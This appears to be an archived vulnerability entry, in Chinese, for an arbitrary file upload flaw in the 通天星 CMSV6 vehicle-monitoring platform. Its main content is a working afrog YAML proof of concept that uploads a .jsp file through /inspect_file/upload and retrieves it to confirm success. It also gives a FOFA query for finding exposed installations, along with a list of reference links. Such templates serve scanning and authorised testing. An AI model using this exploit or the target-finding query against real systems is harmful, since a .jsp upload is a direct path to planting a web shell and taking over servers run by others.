---
title: 'cmsv6-inspect-file-upload: 通天星-CMSV6-inspect_file-upload存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 通天星CMSV6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmsv6-inspect-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/F4YGwk1hl8-1QWJzXI0_MtXLXHQ0YihBx-KogbdnW81UKpgBCl0h0qlELRLuvBbed0nj-FDqXV_kPr5Ew7WZnhjlsrBAEtKpCK37RFDSFRFMB1ldZ50WgbaIsPYwGtEg215Bshahx1A
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9F-CMSV6-inspect_file-upload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_40550150/article/details/137069993
- https://cn-sec.com/archives/2618775.html
- https://www.ddpoc.com/DVB-2024-6568.html
- https://rivers.chaitin.cn/blog/cq941310lnechd242lqg
- https://y4tacker.github.io/2024/05/18/year/2024/5/%E6%B5%85%E6%9E%90%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E5%AE%9A%E4%BD%8D%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://stack.chaitin.com/poc/detail/4664
- https://www.ctfiot.com/182710.html
- https://cn-sec.com/archives/2608299.html
- https://blog.csdn.net/wan___she__pi/article/details/137373231
---

# cmsv6-inspect-file-upload: 通天星-CMSV6-inspect_file-upload存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/F4YGwk1hl8-1QWJzXI0_MtXLXHQ0YihBx-KogbdnW81UKpgBCl0h0qlELRLuvBbed0nj-FDqXV_kPr5Ew7WZnhjlsrBAEtKpCK37RFDSFRFMB1ldZ50WgbaIsPYwGtEg215Bshahx1A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通天星CMSV6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="./open/webApi.html"||body="/808gps/"

## PoC

```yaml
id: cmsv6-inspect-file-upload

info:
  name: 通天星-CMSV6-inspect_file-upload存在任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: body="./open/webApi.html"||body="/808gps/"
  tags: fileupload
  created: 2024/04/04

set:
  randstr: randomLowercase(6)
  randbody: base64Decode("YXNkYWFzZGFzZA==")
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /inspect_file/upload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"uploadFile\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
    output:
      search: '"\"filePath\":\"/upload/software/(?P<filename>.+?)\"".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /upload/software/{{filename}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cmsv6-inspect-file-upload-通天星-cmsv6-inspect-file-upload存在任意文件上传漏洞.yaml`](../../pocs/2025/2025_cmsv6-inspect-file-upload-通天星-cmsv6-inspect-file-upload存在任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cmsv6-inspect-file-upload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9F-CMSV6-inspect_file-upload%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_40550150/article/details/137069993
- https://cn-sec.com/archives/2618775.html
- https://www.ddpoc.com/DVB-2024-6568.html
- https://rivers.chaitin.cn/blog/cq941310lnechd242lqg
- https://y4tacker.github.io/2024/05/18/year/2024/5/%E6%B5%85%E6%9E%90%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E5%AE%9A%E4%BD%8D%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://stack.chaitin.com/poc/detail/4664
- https://www.ctfiot.com/182710.html
- https://cn-sec.com/archives/2608299.html
- https://blog.csdn.net/wan___she__pi/article/details/137373231
